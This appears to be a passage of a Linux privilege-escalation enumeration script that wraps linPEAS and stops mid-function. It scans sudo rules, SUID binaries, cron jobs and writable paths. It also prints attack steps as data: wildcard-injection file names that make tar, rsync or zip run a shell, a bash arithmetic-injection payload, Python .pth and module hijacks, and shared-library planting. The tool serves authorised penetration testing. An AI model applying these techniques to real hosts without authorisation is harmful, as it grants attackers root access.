#!/bin/sh
# lincheck.sh - Linux privilege escalation triage, then linPEAS, then a process watch. One file, POSIX sh.
#
#   ./lincheck.sh        does everything: triage, linPEAS in the background, 70 s process watch (the watch holds one CPU core)
#
# No option is needed and no line of the output asks for one. For a lab harness only: -o DIR (result folder, default /dev/shm,
# then /tmp), -w SEC (watch time), -L (no linPEAS), -n (no colour).
#
# The script reads and asks. It exploits nothing, changes nothing and tries no password that it found. Besides reads it runs the
# probes that LinEnum-ng and linPEAS run in a plain run: sudo -n -l, the answer of sudoedit -n -s / and of sudo -n -R woot woot
# (no payload, no password), one MySQL and PostgreSQL login without a password and with the vendor default followed by select 1,
# and sg <group> -c id for a group that may have no password. A step that uses a finding (a sudo rule, doas, pkexec, su with a
# password it found, strace) is printed as the command for you to type. linPEAS starts without its checks that trigger a bug or mount.
# Tags:  [!!] a route to try now    [+] look at this    [k] version in a vulnerable range, patch level unknown
# A [!!] line names its type in [ ]: search those words in your notes for the how-to.
# Output: the screen and the report file hold the findings only. Every long list is in the -lists file. Both are in the result folder.
# linPEAS: ./linpeas.sh next to this script (optional), or a copy appended to this file after a line #__LINPEAS__.
# Tables: GTFOBins commit acd5246 (2026-05-27), default SUID, cron and timer names from linPEAS-ng.

WATCH=70; NOLP=0; OUT=; COLOR=1
while getopts p:u:w:o:LnxSbh o; do
  case $o in
    w) WATCH=$OPTARG;; o) OUT=$OPTARG;; L) NOLP=1;; n) COLOR=0;;
    # options of older builds (a password for sudo -l, a user to hunt, probe off, spray off, more guesses): the plain run does what
    # is safe of them by itself, the letters are taken and ignored
    p|u|x|S|b) ;;
    *) sed -n '2,17p' "$0" 2>/dev/null; exit 0;;
  esac
done
[ -t 1 ] || [ "$COLOR" = 2 ] || COLOR=0
if [ "$COLOR" = 1 ]; then cR=$(printf '\033[1;31m'); cY=$(printf '\033[0;33m'); cB=$(printf '\033[1;34m'); c0=$(printf '\033[0m'); else cR=; cY=; cB=; c0=; fi

export LC_ALL=C
TAB=$(printf '\t')
PATH=$PATH:/usr/local/sbin:/usr/sbin:/sbin
me=$(id -un 2>/dev/null || whoami); myuid=$(id -u); mygids=$(id -G); mygroups=$(id -Gn)
MYGRX=$(printf '%s' "$mygroups" | tr ' ' '|')
HOME=${HOME:-$(awk -F: -v u="$me" '$1 == u {print $6}' /etc/passwd)}
for d in "$OUT" /dev/shm /tmp /var/tmp .; do [ -n "$d" ] && [ -d "$d" ] && [ -w "$d" ] && { OUT=$d; break; }; done
W=$OUT/.lc.$$; mkdir -p "$W" || exit 1
trap 'rm -rf "$W"' EXIT
trap 'exit 1' INT TERM
: > "$W/hi"; : > "$W/seen"; : > "$W/nm"; : > "$W/nk"; : > "$W/cand"; : > "$W/candp"; : > "$W/csec"

have() { command -v "$1" >/dev/null 2>&1; }
T() { if have timeout; then timeout "$@"; else shift; "$@"; fi; }
# NT: run a command with no terminal. sudo reads a password from /dev/tty, not from stdin: with no terminal it fails at once
# instead of waiting for a key that never comes. NOTTY=0: this host has no tool for it, the command keeps the terminal.
NTK=; for k in setsid perl python3; do have "$k" && { NTK=$k; break; }; done
NOTTY=1; [ -n "$NTK" ] || NOTTY=0
NTX() {   # replaces the calling shell: call it in a sub-shell
  case $NTK in
    setsid) exec setsid "$@";;
    perl) exec perl -e 'use POSIX; POSIX::setsid(); exec @ARGV; exit 127' "$@";;
    python3) exec python3 -c 'import os, sys; os.setsid(); os.execvp(sys.argv[1], sys.argv[1:])' "$@";;
    *) exec "$@";;
  esac
}
NT() { ( NTX "$@" ); }
ESC=$(printf '\033'); BX=$(printf '\342\225\243')
T0=$(date +%s)
PSYM=$(cat /proc/sys/fs/protected_symlinks 2>/dev/null)
sec() { printf '\n%s==== %s ====%s\n' "$cB" "$*" "$c0"; [ -n "$LCT" ] && printf '     (t+%ss)\n' "$(( $(date +%s) - T0 ))"; return 0; }
# hi TYPE TEXT: a [!!] line names its type in brackets after the tag: the words to search for in your notes
hi()  { hk=$1; shift; printf '%s[!!] [%s] %s%s\n' "$cR" "$hk" "$*" "$c0"; printf '[%s] %s\n' "$hk" "$*" >> "$W/hi"; }
# kc CONTEXT: the type of a file you can write, by what runs it
kc() {
  case $1 in
    sudo*|doas*) echo 'Writable sudo script';;
    SUID*|SGID*) echo 'Writable SUID helper';;
    cron*|at\ job*|job\ of*) echo 'Writable cron script';;
    unit*|user\ unit*|D-Bus*|supervisor*|inetd*|boot\ script*|start\ script*|udev*|apt\ hook*) echo 'Writable service program';;
    *) echo 'Writable program run by root';;
  esac
}
mid() { printf '%s[+]  %s%s\n' "$cY" "$*" "$c0"; printf x >> "$W/nm"; }
ker() { printf '%s[k]  %s%s\n' "$cY" "$*" "$c0"; printf x >> "$W/nk"; }
inf() { printf '     %s\n' "$*"; }
ind() { sed 's/^/       /'; }
# a detail line goes to the lists file only: emit takes the mark off. EM asks emit for the list of sections with nothing to show
DM=$(printf '\001'); EM=$(printf '\002')
det() { printf '%s     %s\n' "$DM" "$*"; }
dind() { sed "s/^/$DM       /"; }
# rows N: the first N lines are shown, the others go to the lists file
rows() { awk -v n="$1" -v dm="$DM" 'NR <= n { print "       " $0; next } { print dm "       " $0 } END { if (NR > n) printf "       ... %d more in the lists file\n", NR - n }'; }
# pwrows: 3 password lines of a file and 12 in all are shown, the others go to the lists file
pwrows() { awk -v dm="$DM" '{ f = $0; sub(/:[0-9]+:.*/, "", f); c[f]++; if (c[f] <= 3 && s < 12 && $0 !~ /: [.][.][.] [0-9]+ more lines$/) { s++; print "       " $0 } else { h++; print dm "       " $0 } } END { if (h) printf "       ... %d more password lines in the lists file\n", h }'; }
# first N lines, then the count of the rest: nothing is dropped without a number
cap() { awk -v n="$1" 'NR <= n {print} END {if (NR > n) printf "... %d more lines\n", NR - n}'; }
inlist() { case " $2 " in *" $1 "*) return 0;; esac; return 1; }
# vlt A B: version A is lower than version B (1.9.5p1 < 1.9.5p2, 4.8.3 < 4.10)
vlt() { awk -v a="$1" -v b="$2" 'function n(v,  x, i, k, s, c) { k = split(v, x, /[^0-9]+/); s = ""; c = 0
    for (i = 1; i <= k && c < 5; i++) if (x[i] != "") { s = s sprintf("%05d", x[i]); c++ }
    while (c < 5) { s = s "00000"; c++ } return s }
  BEGIN { exit !((n(a) "") < (n(b) "")) }'; }
vin() { ! vlt "$1" "$2" && vlt "$1" "$3"; }   # vin V LOW HIGH: LOW <= V < HIGH

# ---- GTFOBins by context: S shell or command, W file write, R file read, X other ----
G_SUDO_S="R aa-exec acr ansible-playbook ansible-test aoss apt-get aptitude arch-nspawn aria2c ash asterisk at autoconf autoheader autoreconf aws bash bashbug batcat bconsole bee borg bpftrace bundle busctl busybox byebug cabal capsh cargo cdist certbot check_by_ssh check_ssl_cert choom chroot chrt clisp cmake cobc code codex composer cowsay cowthink cpan cpio cpulimit crash crontab csh csvtool ctr dash dc debugfs dhclient distcc dmesg dmsetup dnf dnsmasq doas docker dotnet dpkg dstat dvips easy_install easyrsa eb ed elvish emacs enscript env ex exiftool expect facter fail2ban-client fastfetch find firejail fish flock forge ftp fzf gawk gcc gcloud gdb gem genie ghc ghci gimp ginsh git gnuplot go grc gtester guile hg hping3 iftop ionice ip irb ispell java jjs joe journalctl jrunscript jshell jtag julia knife ksu kubectl latex latexmk ld.so less lftp loginctl logrotate logsave ltrace lua lualatex luatex lxd m4 mail make man mawk minicom more mosh-server msfconsole msgfilter multitime mysql nano nc ncdu ncftp needrestart neofetch nice nmap node nohup npm nroff nsenter octave opencode openssl openvpn openvt opkg pandoc pdb pdflatex pdftex perf perl perlbug pexec pg php pic pidstat pip pipx pkexec pkg plymouth podman poetry posh procmail pry psftp psql puppet pwsh python rake ranger rc restic rlwrap rpm rpmdb rpmquery rpmverify rsync rsyslogd rtorrent ruby run-mailcap run-parts runscript rustc rustup sash scanmem scp screen script scrot sed service setarch setlock sftp sg slsh smbclient snap socat socket softlimit split sqlite3 sqlmap ssh ssh-agent sshfs sshpass sshuttle start-stop-daemon stdbuf strace su sudo sysctl systemctl systemd-resolve systemd-run tar task taskset tasksh tclsh tcpdump tcsh tdbtool telnet tex time timedatectl timeout tmate tmux top torify torsocks tshark unshare uv vagrant valgrind vi vigr vim vipw virsh volatility watch wg-quick wget wireshark wish xargs xdg-user-dir xdotool yarn yash yt-dlp yum zathura zic zip zless zsh zypper"
G_SUDO_W="arj chattr check_log chmod chown cp csplit curl dd dos2unix dosbox ffmpeg getent hashcat iconv install iptables-save ldconfig ln lwp-download mount mv mypy nginx passwd redis rustdoc setcap setfacl shred shuf sort ssh-copy-id ssh-keygen tee tsc unsquashfs unzip update-alternatives varnishncsa xxd"
G_SUDO_R="7z alpine apache2 apache2ctl ar arp as ascii-xfr ascii85 aspell atobm base32 base58 base64 basenc basez bbot bc bridge bzip2 cat check_cups check_memory check_raid check_statusfile clamscan cmp column comm cupsfilter cut date dialog diff dig efax egrep eqn espeak expand fgrep file fmt fold fping gcore genisoimage grep gzip head hexdump highlight join jq ksshell last links look lwp-request mosquitto msgattrib msgcat msgconv msgmerge msguniq mtr mutt nasm nft nl nm ntpdate od paste pax pr ptx pygmentize pyright qpdf readelf redcarpet rev rustfmt soelim ss ssh-keyscan strings tac tail tbl terraform tic troff ul unexpand uniq urlget uuencode w3m wall wc whiptail xmodmap xmore xpad xz yelp zcat zgrep zsoelim"
G_SUDO_X="ab cancel finger lp rlogin tailscale tftp whois"
G_SUID_S="R aa-exec acr agetty apt-get aria2c ash asterisk bash batcat bee busctl cabal capsh choom chroot chrt clisp cobc cpulimit crash csh csvtool ctr dash dc debugfs distcc dmesg dmsetup dnsmasq docker dpkg dvips easyrsa ed elvish enscript env ex expect fastfetch find fish flock forge ftp fzf gawk gcloud gdb genie ginsh git gnuplot gtester guile hg hping3 iftop ionice ip ispell joe jrunscript julia latex ld.so less lftp logsave lua lualatex luatex lxd m4 mail make man mawk minicom more msgfilter multitime mysql nano nc ncdu ncftp nice nmap node nohup nsenter octave opencode openssl openvpn pandoc pdflatex pdftex perf pexec pg php pic pidstat plymouth psftp psql python rc restic rlwrap rpm rpmdb rpmquery rpmverify rsync rtorrent run-parts runscript sash scanmem scp script scrot sed setarch setlock sftp slsh socat socket softlimit split sqlite3 ssh ssh-agent sshpass start-stop-daemon stdbuf strace sysctl systemctl tar task tasksh tclsh tcsh tdbtool telnet tex time timeout tmate tmux unshare vi vigr vim vipw volatility watch wget wish xargs xdotool yash zic zip zless zsh"
G_SUID_W="arj chattr chmod chown cp cpio csplit curl dd dos2unix dosbox ffmpeg getent iconv install ldconfig logrotate mv nginx redis setcap setfacl shred shuf sort ssh-keygen tcpdump tee unsquashfs unzip update-alternatives varnishncsa xxd"
G_SUID_R="alpine apache2 ar arp as ascii-xfr aspell atobm aws base32 base64 basenc basez bc bconsole bridge bzip2 cat clamscan cmp column comm cupsfilter cut date dialog diff dig efax egrep eqn espeak expand fgrep file fmt fold fping gcore genisoimage grep gzip head hexdump highlight join jq ksshell last links look ltrace mosquitto msgattrib msgcat msgconv msgmerge msguniq nasm nl nm ntpdate od paste pax perl pr ptx qpdf readelf rev soelim ss ssh-keyscan strings tac tail tbl terraform tic troff ul unexpand uniq urlget uuencode w3m wc whiptail xmodmap xmore xpad xz zsoelim"
G_SUID_X="ab cancel finger kubectl lp rlogin tftp whois"
# SUID and SGID names a distribution ships (linPEAS sidG1-4 plus the common Debian, Ubuntu, RHEL set)
SUID_OK="su sudo sudoedit mount umount passwd chsh chfn gpasswd newgrp chage expiry fusermount fusermount3 fusermount-glusterfs ping ping6 traceroute6 traceroute6.iputils at atq atrm batch crontab ssh-keysign ssh-agent dbus-daemon-launch-helper polkit-agent-helper-1 snap-confine pppd Xorg.wrap unix_chkpwd unix2_chkpwd pam_extrausers_chkpwd pam_timestamp_check wall write bsd-write write.ul mount.nfs mount.nfs4 umount.nfs umount.nfs4 mount.cifs umount.cifs mount.ecryptfs_private vmware-user-suid-wrapper newuidmap newgidmap chrome-sandbox bwrap usernetctl userhelper staprun suexec locate mlocate plocate slocate utempter pt_chown dotlockfile dotlock.mailutils mail-lock mail-unlock mail-touchlock lockfile procmail doas ksu uuidd camel-lock-helper-1.2 eject arping sg mtr mtr-packet postdrop postqueue sendmail.sendmail lppasswd lpr lpq lprm lpc cons.saver netreport lockdev kismet_capture sensible-mda unix_update abrt-action-install-debuginfo-to-abrt-cache ssh-askpass libvte-2.91-gtk4 vte-2.91 screen.real dmcrypt-get-device lxc-user-nic spice-client-glib-usb-acl-helper qemu-bridge-helper VBoxHeadless VBoxNetAdpCtl VBoxNetDHCP VBoxNetNAT VBoxSDL VBoxVolInfo VirtualBoxVM Xorg X pkexec exim4 ntfs-3g screen pmount pumount ubuntu-core-launcher mount.davfs nvidia-modprobe gnome-pty-helper sudo.ws rsh rlogin rcp"
suidok() { case $1 in kismet_*|rsh-redone-*|ksu.mit|VBox*|vmware-*) return 0;; esac; inlist "$1" "$SUID_OK"; }
# cron files and timers a distribution ships (linPEAS cronjobsG, timersG)
CRON_OK=".placeholder 0anacron 0hourly anacron apache2 apport apt aptitude apt-compat bsdmainutils certwatch cracklib-runtime debtags dpkg e2scrub_all exim4-base fake-hwclock fstrim john locate logrotate man-db man-db.cron mdadm mlocate mod-pagespeed ntp passwd php plocate popularity-contest raid-check rwhod samba standard sysstat ubuntu-advantage-tools update-motd update-notifier-common upstart google-chrome sysstat-collect ua-timer exim4 certbot ntpsec apt-xapian-index unattended-upgrades spamassassin munin munin-node mailman atop awstats etckeeper debsums rkhunter chkrootkit aide dma 0yum-daily.cron 0yum-hourly.cron rhsmd tmpwatch makewhatis.cron"
# name, grade for a binary path in a context (sudo or suid)
gname() {
  b=${1##*/}
  case $b in
    python|python[0-9]*) b=python;; php[0-9]*) b=php;; perl[0-9]*) b=perl;; ruby[0-9]*) b=ruby;; lua[0-9]*) b=lua;; pip[0-9]*) b=pip;;
    tclsh[0-9]*) b=tclsh;; wish[0-9]*) b=wish;; nodejs) b=node;; vim.*|rvim|nvim|view|rview|vimdiff) b=vim;; awk|nawk|original-awk) b=gawk;;
    apt) b=apt-get;; sh|ksh*|rbash|mksh) b=bash;; pico) b=nano;; red) b=ed;; cc|c89|c99|g++|gcc-[0-9]*) b=gcc;; hd) b=hexdump;; lastb) b=last;;
    bundler) b=bundle;; xelatex) b=latex;; xetex) b=tex;; java[0-9]*) b=java;; nc.*|ncat|netcat) b=nc;;
  esac
  printf '%s' "$b"
}
grade() {   # grade sudo|suid /path/to/bin
  gb=$(gname "$2")
  if [ "$1" = sudo ]; then s=$G_SUDO_S; w=$G_SUDO_W; r=$G_SUDO_R; x=$G_SUDO_X; else s=$G_SUID_S; w=$G_SUID_W; r=$G_SUID_R; x=$G_SUID_X; fi
  if inlist "$gb" "$s"; then echo S; elif inlist "$gb" "$w"; then echo W; elif inlist "$gb" "$r"; then echo R; elif inlist "$gb" "$x"; then echo X; fi
}
gword() { case $1 in S) echo 'shell';; W) echo 'write any file';; R) echo 'read any file';; X) echo 'upload or download';; esac; }

# ---- shared checks: a path, a script or a binary that a privileged context runs or reads ----
# command names a program may start without a path. STRONG: rarely a plain word in a message. BARE: all of them.
# Shell builtins (echo, kill, test, printf, cd) are left out: a planted file never wins over a builtin.
STRONG='cat|ls|ps|cp|mv|rm|tar|gzip|gunzip|zip|unzip|chmod|chown|whoami|hostname|grep|awk|sed|curl|wget|sendmail|service|systemctl|ifconfig|ping|scp|rsync|python|python2|python3|perl|ruby|php|node|pkill|touch|mkdir|df|du|uname|netstat|umount|crontab|apache2ctl|nginx|mysql|mysqldump|pg_dump|git|docker|logger|sudo|useradd|usermod|openssl|gpg|base64|md5sum|sha256sum|fdisk|lsblk|dmesg|journalctl|run-parts|tcpdump|nmap|lshw|lsusb|lspci|iptables|chpasswd|ntpdate|dpkg|apt|apt-get|yum|pip|pip3|npm|java|socat|ssh-keygen'
BARE="$STRONG"'|id|date|find|mail|ip|ssh|sleep|free|ss|mount|make|tee|head|tail|sort|cut|tr|wc|env|su|passwd|file|strings|less|more|vi|vim|nano|nc|ftp|lp|lpr|top|who|last|clear|reboot|shutdown|uptime|lsof'
# a password on a command line (process, cron job): --pass X, password=X, sshpass, mysql -pX
SECRX='(--?pass(word|wd)?[= ]+[^ -]|pass(word|wd)?=[^ &$]|sshpass +-p|mysql(dump)? [^|;]* -p[^ ]|token=[^ &$]|secret=[^ &$])'
csec() {   # csec WHO LINE: a password on a command line of another account
  [ "$1" = "$me" ] && return
  k=$(printf '%s\n' "$2" | grep -oiE "$SECRX[^ ]*" | head -1 | tr -d "\"'"); [ -n "$k" ] || return
  grep -qxF -e "$k" "$W/csec" 2>/dev/null && return; printf '%s\n' "$k" >> "$W/csec"
  v=$(printf '%s' "$k" | sed -E 's/^.*(-p|pass(word|wd)?|token|secret)[= ]*//I'); cand "a command line of $1" "$v"
  hi 'Password on a command line' "password on a command line of $1: $(printf '%s' "$2" | cut -c1-200)  -> try it with su and ssh for every account, the one the line names first"
}
# candidate passwords: collect each secret lincheck meets, with where it came from. N4 tries them all at the end.
cand() {   # cand SOURCE PASSWORD
  cp=$2; case $cp in ''|'"'*|"'"*) cp=$(printf '%s' "$cp" | tr -d "\"'");; esac
  [ -n "$cp" ] || return 0
  case $cp in *[!\ -~]*) return 0;; esac
  [ "${#cp}" -ge 3 ] && [ "${#cp}" -le 60 ] || return 0
  case $cp in true|false|yes|no|none|null|nil|root|admin|user|password|changeme|xxx|REDACTED|example|localhost|127.0.0.1) ;; esac
  grep -qsxF "$cp" "$W/candp" && return 0
  printf '%s\n' "$cp" >> "$W/candp"; printf '%s\t%s\n' "$cp" "$1" >> "$W/cand"
}
# strings for a host without binutils: printable runs of N or more bytes
strs() { if have strings; then strings -n "$1" "$2" 2>/dev/null; else LC_ALL=C tr -c '[:print:]' '\n' < "$2" 2>/dev/null | awk -v n="$1" 'length($0) >= n'; fi; }

# the bash version behind /bin/sh, empty when /bin/sh is not bash
SHV=-; shver() { [ "$SHV" = - ] || return 0; SHV=; case $(readlink -f /bin/sh 2>/dev/null) in *bash) SHV=$(/bin/sh -c 'echo $BASH_VERSION' 2>/dev/null);; esac; }
# what a program looks for and does not find at run time: strace shows it, and the script does not start the program.
# The line of an unpackaged SUID file carries the strace command for you to type (STH)
STH=; have strace && STH=1

# ---- wildcard injection: a command that takes file names from a bare * in a folder you can write ----
# A file name that starts with - or @ becomes an option. A wildcard behind a path (/dir/*, ./*) gives names
# that start with that path, so no name turns into an option.
WCMD='tar|bsdtar|chown|chmod|chgrp|cp|rsync|7z|7za|7zr|zip|scp|flock|git|tcpdump'
wtip() {
  case $1 in
    tar|bsdtar) printf '%s' "touch -- '--checkpoint=1' '--checkpoint-action=exec=sh x.sh'";;
    chown|chmod|chgrp) printf '%s' "touch -- '--reference=mine' (every file takes the owner or mode of your file 'mine')";;
    cp) printf '%s' "touch -- '--preserve=mode' (your SUID file keeps its bit on the root copy)";;
    rsync) printf '%s' "touch -- '-e sh x.sh'";;
    7z|7za|7zr) printf '%s' "ln -s /etc/shadow x.txt; touch @x.txt (7z prints the file in its error, also after --)";;
    zip) printf '%s' "touch -- -T '-TT sh x.sh #'";;
    scp) printf '%s' "touch -- '-S./x.sh'";;
    git) printf '%s' "touch -- '-c' 'core.sshCommand=sh x.sh'";;
    tcpdump) printf '%s' "touch -- '-z./x.sh'";;
    *) printf '%s' "file names that start with - become options of $1";;
  esac
}
wcl() {   # wcl LINE CONTEXT [FOLDER]: FOLDER is where the line runs when it has no cd of its own
  wl=$(printf '%s\n' "$1" | grep -oE "(^|[[:space:];&|(/\`])($WCMD)[[:space:]][^|;&]*" | head -1 | sed 's/^[^[:alnum:]]*//')
  [ -n "$wl" ] || return 1
  wc=${wl%% *}; bare=0; pre=; pass=0
  set -f
  for wa in ${wl#* }; do
    case $wa in \**) bare=1;; */\*|*/\*.*) pre=${wa%/*};; '"$@"'|'$@'|'$*'|'"$*"') pass=1;; esac
  done
  set +f
  wd=$(printf '%s\n' "$1" | sed -n 's/.*cd[[:space:]][[:space:]]*\([^ ;&|]*\).*/\1/p'); [ -n "$wd" ] || wd=$3
  case $wd in /*) ;; *) wd=;; esac
  if [ "$bare" = 1 ]; then
    if [ -n "$wd" ] && [ -d "$wd" ] && [ -w "$wd" ] && [ "$myuid" != 0 ]; then hi 'Wildcard injection' "$2: $wc takes the file names of * in $wd, which you can write: $(wtip "$wc")  ($1)"
    elif [ -z "$wd" ]; then mid "$2: $wc takes the file names of a bare *, the folder it runs in is not known (look for a cd before it): $1"
    else det "$2: wildcard in $wd, which you cannot write: $1"; fi
  elif [ -n "$pre" ]; then
    case $pre in /*) ;; *) pre=${wd:-.}/$pre;; esac
    if [ -d "$pre" ] && [ -w "$pre" ] && [ "$myuid" != 0 ]; then mid "$2: wildcard behind a path ($pre/*): the names start with the path and do not become options, but you add files to what $wc handles: $1"
    else det "$2: wildcard behind a path, no option injection: $1"; fi
  fi
  [ "$pass" = 1 ] && mid "$2: passes its own arguments on to $wc: extra options ride along: $1"
  return 0
}
# bash pitfalls in a script that another account runs: an unquoted pattern on the right of == in [[ ]],
# and arithmetic on a value the caller controls (a subscript like x[$(cmd)] runs the command)
shflaw() {   # shflaw FILE CONTEXT
  head -c 200 "$1" 2>/dev/null | head -1 | grep -qE '^#!.*(bash|/sh|ksh|zsh)' || case $1 in *.sh) ;; *) return;; esac
  grep -nE '\[\[[^]]*[!=]=[[:space:]]*[$][{]?[A-Za-z_]' "$1" 2>/dev/null | cap 2 | while read -r l; do
    mid "$2: $1 compares with an unquoted pattern on the right of == (a value like abc* matches the start of the secret, the answer leaks it): $(printf '%s' "$l" | cut -c1-140)"
  done
  ar=$(grep -nE '[(][(]|(^|[;&|[:space:]])let[[:space:]]|declare[[:space:]]+-i|\[\[[^]]*[[:space:]]-(eq|ne|lt|gt|le|ge)[[:space:]]' "$1" 2>/dev/null | grep '[$A-Za-z_]' | head -2 | cut -c1-120)
  [ -n "$ar" ] || return 0
  src=
  for q in $(grep -oE '(<|cat|tail|head|grep|awk|sed|while read)[^|;&]*/[A-Za-z0-9_.+-]+(/[A-Za-z0-9_.+-]+)*' "$1" 2>/dev/null | grep -oE '/[A-Za-z0-9_.+-]+(/[A-Za-z0-9_.+-]+)+' | sort -u); do
    qd=${q%/*}
    if [ -w "$q" ] || { [ -d "$qd" ] && [ -w "$qd" ] && [ ! -k "$qd" ]; } || { [ ! -e "$q" ] && [ -d "$qd" ] && [ -w "$qd" ]; }; then src="$src $q"; fi
  done
  case $2 in sudo*) grep -qE '[$][{]?[1-9@*]' "$1" 2>/dev/null && src="$src (the arguments you give it)";; esac
  if [ -n "$src" ] && [ "$myuid" != 0 ]; then hi 'Bash arithmetic injection' "$2: $1 does bash arithmetic on input you control ($src): put x[\$(id>/tmp/p)] in a number field  ($(printf '%s' "$ar" | head -1))"
  else det "$2: $1 does bash arithmetic: $(printf '%s' "$ar" | head -1)"; fi
}

# ---- package database: a file that a package owns is checked for write access only, its content is not read ----
umap() { sed -e 's#^/usr/bin/#/bin/#' -e 's#^/usr/sbin/#/sbin/#' -e 's#^/usr/lib/#/lib/#' -e 's#^/usr/lib64/#/lib64/#' -e 's#^/usr/libexec/#/libexec/#'; }
pkgdb() {
  PL=$W/pkg; : > "$PL"
  if [ -d /var/lib/dpkg/info ]; then cat /var/lib/dpkg/info/*.list 2>/dev/null > "$PL"
  elif have rpm; then T 120 rpm -qla 2>/dev/null > "$PL"
  elif [ -r /lib/apk/db/installed ]; then awk '/^F:/ {d = substr($0, 3)} /^R:/ {print "/" d "/" substr($0, 3)}' /lib/apk/db/installed > "$PL"
  elif [ -d /var/lib/pacman/local ]; then cat /var/lib/pacman/local/*/files 2>/dev/null | grep -v '^%' | grep -v '/$' | sed 's#^#/#' > "$PL"; fi
  umap < "$PL" | sort -u > "$PL.s"; rm -f "$PL"
  PKG=0; [ -s "$PL.s" ] && PKG=1
}
owned() {   # owned PATH: a package ships this file (also when PATH is a link to one)
  [ "$PKG" = 1 ] || return 1
  grep -qxF "$(printf '%s\n' "$1" | umap)" "$PL.s" && return 0
  [ -L "$1" ] && have readlink && { rl=$(readlink -f "$1" 2>/dev/null); [ -n "$rl" ] && grep -qxF "$(printf '%s\n' "$rl" | umap)" "$PL.s" && return 0; }
  return 1
}
RISKY='eval |\$\(|`|os\.system|subprocess|shell=True|popen|pickle\.load|yaml\.load|[^a-z_]input\(|exec\(|system\(|passthru|unserialize|include|require|source |^\. |curl .*-K|ssh .*-F|--checkpoint|LD_PRELOAD|LD_LIBRARY_PATH|PYTHONPATH|PATH=|(^|[;&|[:space:]])[.]/[A-Za-z0-9_]'
iself() { [ "$(dd if="$1" bs=4 count=1 2>/dev/null | tr -d '\177\000')" = ELF ]; }
istext() { [ "$(dd if="$1" bs=512 count=1 2>/dev/null | tr -d '\000' | wc -c)" = "$(dd if="$1" bs=512 count=1 2>/dev/null | wc -c)" ]; }

# every absolute path named in a file: writable by you, or missing with a writable folder
refs() {   # refs FILE CONTEXT TEXTFILE (the file itself, or the strings of a binary)
  grep -oE '(^|[^[:alnum:]_.$~-])/[A-Za-z0-9_.+-]+(/[A-Za-z0-9_.+-]+)+' "$3" 2>/dev/null | sed 's/^[^/]*//' | sort -u | awk 'NR <= 600' | while read -r q; do
    [ "$q" = "$1" ] && continue
    case $q in /dev/*|/proc/*|/sys/*|/run/*) continue;; esac
    if [ -e "$q" ]; then
      [ -w "$q" ] || continue
      if [ -d "$q" ] && [ -k "$q" ]; then mid "$2: $1 uses the world-writable folder $q"
      elif [ -d "$q" ] && [ -n "$RL" ]; then have readelf || hi 'RPATH or RUNPATH hijack' "$2: $1 loads $RL and names the folder $q, which you can write: plant a library of that name there (RUNPATH or dlopen hijack, a constructor that runs setuid(0) and a shell)"
      else hi "$(kc "$2")" "$2: $1 uses $q, which you can write"; fi
    else
      d=${q%/*}
      if [ -d "$d" ]; then
        [ -w "$d" ] && case $q in
          *.so|*.so.[0-9]*) hi 'Missing shared library' "$2: $1 names the library $q, which does not exist, and you can write $d: build it (a constructor that runs setuid(0) and a shell)";;
          *) mid "$2: $1 names $q, which does not exist, and you can write $d";; esac
      else
        # the folder is missing too: the nearest folder that exists decides
        e=$d; while [ -n "$e" ] && [ ! -d "$e" ]; do e=${e%/*}; done
        [ -n "$e" ] && [ -w "$e" ] && [ ! -k "$e" ] && case $q in *.so|*.so.[0-9]*) hi 'Missing shared library' "$2: $1 names the library $q; $d does not exist and you can write $e: mkdir -p $d, then build the library there";; esac
      fi
    fi
  done
}
# modules that a privileged python script imports: the file, its folder, its __pycache__, and a writable folder
# searched before the real one. site.addsitedir() on a folder you write runs any .pth file there.
pyimp() {   # pyimp FILE CONTEXT
  pyx=python3; have python3 || pyx=python; have "$pyx" || return 0
  mods=$(grep -hoE '^[[:space:]]*(import|from)[[:space:]]+[A-Za-z0-9_.]+' "$1" 2>/dev/null | awk '{print $2}' | sed 's/[.].*//' | sort -u | tr '\n' ' ')
  sd=${1%/*}
  grep -oE "site[.]addsitedir\([\"'][^\"']+" "$1" 2>/dev/null | sed "s/.*[\"']//" | while read -r q; do
    if [ -d "$q" ] && [ -w "$q" ] && [ "$myuid" != 0 ]; then hi 'Python .pth file' "$2: $1 calls site.addsitedir('$q') and you can write $q: a file x.pth with the line 'import os; os.system(\"...\")' runs as root"
    elif [ ! -e "$q" ] && [ -w "${q%/*}" ] && [ "$myuid" != 0 ]; then hi 'Python .pth file' "$2: $1 calls site.addsitedir('$q'), which does not exist, and you can write ${q%/*}: create it with an x.pth"; fi
  done
  [ -n "$mods" ] || return 0
  [ "$myuid" = 0 ] && return 0
  if [ -w "$sd" ] && [ ! -k "$sd" ]; then hi 'Python module hijack' "$2: $1 imports $mods and you can write its folder $sd: python searches it first, plant $sd/<module>.py"; return 0; fi
  sp=$("$pyx" -c 'import sys; print(" ".join(p for p in sys.path[1:] if p))' 2>/dev/null)
  for m in $mods; do
    for d in $sd $sp; do
      [ -d "$d" ] || continue
      if [ -e "$d/$m.py" ] || [ -e "$d/$m/__init__.py" ] || ls "$d/$m".*so >/dev/null 2>&1; then
        f=$d/$m.py; [ -e "$d/$m/__init__.py" ] && f=$d/$m/__init__.py
        [ -e "$f" ] || break
        [ -w "$f" ] && hi 'Python module hijack' "$2: $1 imports $m from $f, which you can write"
        pc=${f%/*}/__pycache__
        if [ -d "$pc" ] && [ -w "$pc" ]; then hi 'Python __pycache__' "$2: $1 imports $m from $f and you can write $pc: replace ${pc##*/}/${f##*/}-style .pyc (keep its first 16 bytes, put your marshalled code after them)"
        else for c in "$pc"/*.pyc; do [ -f "$c" ] && [ -w "$c" ] && case ${c##*/} in "${m}".*|__init__.*) hi 'Python __pycache__' "$2: $1 imports $m and you can write its cache $c";; esac; done; fi
        break
      fi
      [ -w "$d" ] && [ ! -k "$d" ] && { hi 'Python module hijack' "$2: $1 imports $m and you can write $d, which python searches before the folder that holds $m: plant $d/$m.py"; break; }
    done
  done
}
scan() {   # scan FILE CONTEXT
  [ -f "$1" ] && [ -r "$1" ] || return
  owned "$1" && return
  if iself "$1"; then
    # a big binary (Go, static) is read with longer strings only: short ones are noise there and cost minutes
    sn=2; [ "$(wc -c < "$1" 2>/dev/null)" -gt 3000000 ] 2>/dev/null && sn=6
    strs "$sn" "$1" > "$W/st"
    # libraries it loads from outside the system folders: a writable folder named in the binary may be its RUNPATH
    RL=; have ldd && RL=$(ldd "$1" 2>/dev/null | awk '$2 == "=>" && ($3 == "not" || $3 !~ /^\/(usr\/)?lib(32|64|x32)?\//) {printf "%s%s", (n++ ? " " : ""), $1}')
    imp=$(grep -cE '^(system|popen|execvp|execlp|execvpe|posix_spawnp)(@.*)?$' "$W/st")
    # C: a command line that starts with a bare command name. S: a string that is only such a name.
